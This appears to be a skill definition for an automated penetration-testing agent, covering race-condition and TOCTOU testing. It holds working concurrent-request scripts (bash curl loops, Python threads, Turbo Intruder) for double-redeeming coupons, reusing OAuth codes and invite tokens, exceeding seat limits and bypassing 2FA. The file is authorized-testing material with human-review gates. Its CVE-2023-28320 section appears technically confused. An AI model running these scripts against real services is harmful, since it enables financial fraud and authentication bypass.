---
skill_id: skill.family.race_condition
name: Race Condition / TOCTOU
version: 1.1.0
category: vulnerability_testing
family_id: race_condition
phase_ids:
- P16
- P19
- P20
status: approved
supported_target_types:
- url
- subdomain
- domain
risk_level: medium
noise_level: medium
requires_authorization: true
required_tools:
- nuclei-race
optional_tools:
- curl-headers
fallback_tools:
- curl-headers
evidence_required:
- request_response_pair
- validation_signal
exit_criteria:
  minimum_tools_attempted: 1
  minimum_evidence_items: 1
  validator_required: true
retry_policy:
  max_attempts: 2
  change_payload_on_retry: true
attack_chain_opportunities: []
allowed_execution_modes:
- safe_validation
- controlled_pentest
safety_rules:
  destructive_payloads_allowed: false
  scope_guard_required: true
legacy_skill_ids:
- skill.vuln.race_condition
aliases:
- race condition
- toctou
- time of check
- concurrent request
- coupon bypass
- parallel request
source_report_ids: []
changelog:
- version: 1.0.0
  date: '2026-11-24'
  change: Unificação na família canônica race_condition (skill.family.*), derivada de test_families.py
  requires_human_review: false
---
# Objective

Race Condition / TOCTOU — Operação executada múltiplas vezes em janela concorrente (cupom aplicado 2x, limite excedido).

Família canônica `race_condition` (registro: `backend/app/services/test_families.py`).
IDs legados que creditam esta família: `skill.vuln.race_condition`.

# When To Use

- Fase(s) primária(s): P19
- Fases relacionadas: P16, P19, P20
- Gatilhos/aliases: race condition, toctou, time of check, concurrent request, coupon bypass, parallel request

# Preconditions

- Superfície correspondente descoberta nas fases de recon (P01–P09)
- Autorização de teste ativo conforme `safety_rules`
- Ferramentas da família disponíveis no runner: `nuclei-race`

# Execution Strategy

1. single-packet attack (HTTP/2) ou last-byte sync para alinhar chegada
2. alvos: cupom, transferência, voto, limite de uso, convite

# Tool Mapping

| Tool | Purpose | When |
|------|---------|------|
| nuclei-race | templates de race | stage 1 |

# Payload Candidates

- Ver técnicas manuais acima; probes ativos usam payloads do pack operacional.

# Expected Evidence

| Evidence Type | Description | Required |
|--------------|-------------|---------|
- strong: efeito duplicado observado (2 confirmações de operação única)
- weak: respostas simultâneas sem efeito duplicado

Política de evidência: race_condition: sem efeito duplicado observado = candidate

# Validation Logic

- **Sinal de confirmação**: Operação executada múltiplas vezes em janela concorrente (cupom aplicado 2x, limite excedido).
- **Método seguro**: Rajada paralela pequena e documentada em endpoint de teste próprio — sem esgotar recurso real.
- **Ferramentas de confirmação**: `nuclei-race`

Status: `validated` somente com o sinal forte; evidência fraca = `candidate`;
ausência de superfície = `not_applicable` (nunca silêncio).

# Retry Strategy

- Tentativa 1: ferramenta primária da família
- Tentativa 2: fallback com encoding/payload alternativo (ver pack operacional)

# Post-Execution Updates

```json
{
  "cross_phase_memory.race_condition": ["<achados da família>"],
  "phase_ledger.<fase>.status": "completed|partial|blocked",
  "family": "race_condition"
}
```

# Changelog

### 1.1.0
- Consolidado o conteúdo detalhado das skills legadas (skill.vuln.race_condition) nesta família.

### 1.0.0
- Source: unificação de nomenclatura (skill.family.*) — registro canônico de famílias
- Approved by: platform
- Approved at: 2026-11-24T00:00:00Z

## Técnicas Detalhadas (Consolidado das Skills Legadas)

### skill.vuln.race_condition — Race Condition Risk Assessment

> Fonte: `skills/vulnerability_testing/race_condition.md` (superseded_by skill.family.race_condition)

### Objective

Assess race-condition and TOCTOU (Time-of-Check to Time-of-Use) risk. A race condition vulnerability exists when the window between a state check and the state change is exploitable by sending multiple concurrent requests, allowing the check to pass multiple times before the change is committed.

### When To Use

Use when reports or memory mention:
- Gift card or coupon code reuse (double redemption)
- Free trial / subscription limit bypass
- Vote/like double submission
- Duplicate payment processing
- Quota bypass (exceeding workspace/user limits)
- 2FA code multi-use
- Concurrent upload/transaction processing
- Account balance manipulation
- Following/unfollowing race to reach inconsistent state

### Preconditions

- Disposable test object/account exists (coupon code owned by test account, disposable resource).
- Human review approves any concurrent request reproduction.
- No financial, destructive or real-user state is affected.
- Single-use resources (coupon codes, tokens) must be test-only.

### Offensive Reasoning

- O que essa descoberta pode permitir? Bypassing state, quota or transaction controls.
- Isso pode gerar pivo? Creates business impact (financial loss, limit bypass) rather than technical foothold.
- Isso pode expor credenciais? Usually no.
- Isso pode aumentar superficie? Reveals weak transaction boundaries and non-atomic operations.
- Isso pode virar cadeia de risco? Yes, race plus business logic can amplify impact.

Common HackerOne patterns (TOPRACECONDITION):
- **Gift card double redemption**: Two concurrent `/redeem?code=XYZ` → both succeed, credit applied twice.
- **Coupon multi-use**: Race on `/apply-coupon` → coupon applied 3–5 times in a single order.
- **Limit bypass**: Send 10 concurrent `/create-workspace` requests when limit is 1 → creates multiple workspaces.
- **2FA race**: Send two login requests simultaneously, one with valid OTP — both may authenticate.
- **Follow/unfollow**: Race on `/follow` and `/unfollow` → inconsistent state (followed count wrong, can't unfollow).
- **Payment duplicate**: Two concurrent checkout requests for same cart → charged twice or order duplicated.
- **Single-packet attack (HTTP/2)**: Send multiple requests in one TCP packet — server receives them simultaneously, eliminating network jitter from the race window.

### Execution Strategy

**HOW to identify the race window:**
1. Identify the vulnerable operation: a single-use resource (coupon, OTP, token) or a limit-enforced action.
2. Capture the single legitimate request and confirm the baseline (one redemption = one credit).
3. Identify whether the server's check and update are in separate database operations (TOCTOU window exists if they are).

**HOW to test — technique selection:**

#### Technique 1: Bash parallel requests (simplest)
```bash
### Send 5 concurrent requests at once
for i in {1..5}; do
  curl -s -X POST https://target.com/api/redeem \
    -H "Authorization: Bearer TEST_TOKEN" \
    -H "Content-Type: application/json" \
    -d '{"code":"TEST_COUPON_CODE"}' \
    -w "\n--- REQ $i STATUS: %{http_code} ---\n" &
done
wait
### If multiple requests return 200 "redeemed": race condition confirmed
```

#### Technique 2: Turbo Intruder single-packet attack (HTTP/2) — requires human review
```python
### Turbo Intruder script for single-packet attack
### Sends all requests in a single HTTP/2 packet to eliminate network jitter
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=1,
        requestsPerConnection=10,
        pipeline=True
    )
    for i in range(10):
        engine.queue(target.req)

def handleResponse(req, interesting):
    if '200' in req.response:
        table.add(req)
```

#### Technique 3: HTTP/1.1 last-byte synchronization — requires human review
```bash
### Send request bodies without the final byte, then flush all simultaneously
### This synchronizes server processing across multiple connections
### Requires Burp Suite Repeater or manual socket implementation
### Document this as "planned reproduction — requires human review"
```

#### Step: Verify state after race
```bash
### After sending concurrent requests, verify server-side state
curl -s "https://target.com/api/account/balance" \
  -H "Authorization: Bearer TEST_TOKEN" | jq '.balance'
### Compare: baseline balance + expected_single_redemption vs actual balance
### If balance = baseline + (N * redemption_value) where N > 1: race confirmed

### Or check audit log
curl -s "https://target.com/api/account/transactions" \
  -H "Authorization: Bearer TEST_TOKEN" | jq '.[].type'
### Count duplicate entries
```

#### Negative control: single sequential request
```bash
### Confirm that a single request produces the expected single result
curl -s -X POST https://target.com/api/redeem \
  -H "Authorization: Bearer TEST_TOKEN" \
  -d '{"code":"TEST_COUPON_CODE_2"}' \
  | tee single_redemption.txt
### Verify: exactly one credit applied
```

### Tool Mapping

- curl: single baseline and parallel bash test.
- turbo_intruder: single-packet attack via Burp Suite (human-reviewed execution).
- manual_review: required for concurrency reproduction approval.
- manual_http_probe: browser-only workflow capture.

### Payload Candidates

- No special payload by default — the race is in the timing, not the content.
- Same request sent multiple times concurrently.
- Same coupon/token/code used in all concurrent requests.
- For limit bypass: the resource creation request at the limit boundary.

### MCP Execution Requirements

Compile a Tool Plan for `curl` via MCP for baseline observation only. Document the concurrent execution plan and flag it for human review. Do not auto-execute bash parallel bursts without explicit approval.

### Expected Evidence

For each race condition test:

- `operation_description`: what the single operation does (e.g., "applies coupon, credits $5 to balance").
- `baseline_single_request`: single request response showing normal operation (1 credit applied).
- `concurrent_execution_plan`: description of how N concurrent requests would be sent (bash parallel, Turbo Intruder, HTTP/2 single-packet). Mark as human-reviewed.
- `concurrent_execution_result`: if executed — response from each concurrent request, number that returned success.
- `state_verification`: GET request showing account state after concurrent execution (balance, count, log entries).
- `timing_window_indicator`: any response timing difference between check and update that suggests a TOCTOU window.
- `negative_control`: sequential single request showing correct single-operation behavior.

**HOW to confirm race condition:**
- Multiple concurrent requests all return 200/success (not just the first one).
- Server-side state shows N × operation effect (N credits, N workspace creations, etc.).
- Audit/transaction log shows duplicate entries for the same resource.
- If only timing-based evidence: response time analysis showing non-atomic check-then-update.

### Validation Logic

**HOW to validate — step by step:**

1. **Document the TOCTOU window**: Identify the database operations: (a) check if coupon is valid → (b) mark coupon as used. These must be non-atomic for race to exist.
2. **Execute baseline**: Confirm a single request works and produces exactly one result.
3. **Document concurrent plan and get human review approval**.
4. **Execute concurrent requests** (if approved): Send N requests within milliseconds.
5. **Verify state**: Check account balance/count/log for N× effect.
6. **Run negative control**: Sequential request shows single effect.

Status decisions:
- `validated`: Multiple concurrent requests all succeed AND server state shows N× effect. Requires state verification.
- `partial`: Timing window exists (identified via response analysis) but controlled concurrent execution was not performed (requires human review still pending).
- `inconclusive`: Server uses atomic operations (database transaction with lock) — concurrent requests serialize correctly.
- `blocked`: No disposable test resource, real financial state involved, or human review not approved.

**Distinguish retry/idempotency from vulnerability**: If an endpoint is intentionally idempotent (second request returns "already redeemed" but with 200 code), this is NOT a race condition — check the response body carefully.

### Retry Strategy

No automatic retry. Human review is required for concurrent replay.

If the first bash parallel test shows no race:
- Increase concurrency (from 5 to 10–20 requests).
- Use Turbo Intruder single-packet attack to eliminate network jitter (requires human review).
- Try HTTP/2 to exploit the single-packet synchronization.
- Check if the race window only exists in specific server load conditions (note as partial finding).

#### reddelexc Techniques (2.1.0)

##### Email Activation → Infinite Resource Grant
Some apps grant resources (currency, credits, quota) on email verification. If email can be re-verified:
```bash
### 1. Complete initial email verification → receive N credits
### 2. Change email to a new address
### 3. Re-verify → receive N credits again
### 4. Repeat with infinite fresh email addresses
```
Race window: between account state `email_pending_verification` → `email_verified`.

##### Race Condition in OAuth Grant Processing
OAuth `authorization_code` should be single-use. If server doesn't atomically invalidate it:
```bash
### Send 10 parallel token exchanges for the same code
for i in $(seq 1 10); do
  curl -sS -X POST 'https://target.com/oauth/token'     -d "code=$AUTH_CODE&client_id=X&client_secret=Y&grant_type=authorization_code" &
done; wait
### Check if multiple access_tokens are returned for the same code
```

##### 2FA Bypass via Race Window (HackerOne $X)
The 2FA check happens after password verification but before session creation:
```python
### Turbo Intruder: send 20 identical login requests in single HTTP/2 packet
### Some will slip through the TOCTOU window between "2FA not yet required" and "session created"
```
Target: apps where 2FA is async-checked by a separate microservice.

##### Subscription Seat Limit Bypass
```bash
### Hit "invite member" endpoint in parallel to exceed org seat limit
for i in $(seq 1 50); do
  curl -sS -X POST 'https://target.com/org/invite'     -H "Authorization: Bearer $TOKEN"     -d "{"email": "user$i@example.com"}" &
done; wait
### Check if more seats were granted than the plan allows
```

#### codebygk Techniques (3.0.0)

##### Verification Check Bypass via Race Condition ($3,000)
Sequential validation steps are vulnerable to concurrent requests:
```bash
### Pattern: system checks condition (e.g., "is verified?") then performs action
### If check and action are not atomic, race between them
### Example: invite link with use_count validation
### Step 1: capture single-use invite verification request
### Step 2: send 20 concurrent requests using the same invite
python3 -c "
import threading, requests
TOKEN = 'single-use-token-here'
def redeem():
    r = requests.post('https://target.com/invite/redeem',
                      json={'token': TOKEN},
                      headers={'Authorization': 'Bearer user_token'})
    print(r.status_code, r.text[:100])
threads = [threading.Thread(target=redeem) for _ in range(20)]
[t.start() for t in threads]
[t.join() for t in threads]
"
### Multiple 200 responses = race condition bypassing single-use check
```

##### siglongjmp Race Condition (CVE-2023-28320 — $480)
Signal handler + longjmp combination in C/C++ creates race condition:
```bash
### Pattern: application uses signal handlers that call longjmp/siglongjmp
### during concurrent operations on shared state
### Detection: check for curl < 8.1.0 (CVE-2023-28320), or similar in OpenSSL
curl --version | head -1
### If curl < 8.1.0 → vulnerable to resolver-triggered siglongjmp race
### Test: trigger DNS resolution timeout during concurrent operation
curl -s --max-time 1 "https://slowdns.target.com/path" &
curl -s "https://target.com/api/data" &
### Crash or unexpected state = race condition in signal handler
```

### Chaining Opportunities

- Race condition to business logic abuse (financial fraud).
- Double-spend or quota-bypass impact.
- Race plus IDOR: race to access object between creation and permission application.
- Race plus account state: concurrent login/logout to reach inconsistent session state.

### False Positive Controls

- Confirm duplicate state server-side (count entries, check balance).
- Distinguish retry/idempotency (intentional) from vulnerability (unintended).
- Avoid load-induced noise (slow server can cause sequential requests to appear concurrent).
- Use unique test resources per run to avoid cross-contamination.

### Post-Execution Updates

Update business risk hypotheses, evidence limitations and review queue.

#### Changelog

##### 3.0.0
- Source: codebygk/hackerone-bug-bounty-reports
- Change type: technique_enrichment
- Added: Verification check bypass via concurrent requests ($3k pattern), CVE-2023-28320 siglongjmp race condition in curl ($480).
- Approved by: human_review
- Approved at: 2026-05-25T00:00:00Z

##### 2.1.0
- Source: reddelexc/hackerone-reports
- Change type: technique_enrichment
- Added: email re-verification infinite credits, OAuth code race, 2FA race bypass window, subscription seat bypass from reddelexc TOPRACEONDITION.
- Approved by: human_review
- Approved at: 2026-05-25T00:00:00Z

##### 2.0.0
- Source: hackerone-tops-reports-2026-05-20
- Change type: major_improvement
- Added learning: Single-packet attack (HTTP/2), Turbo Intruder methodology, bash parallel technique, limit bypass pattern, TOCTOU window identification from TOPRACECONDITION.
- Added: HOW to identify the TOCTOU window, exact bash parallel command, state verification steps, distinguish idempotency from race.
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z

##### 1.0.0
- Source: reddelexc-hackerone-toplists-2026-05-20
- Change type: initial_skill
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z
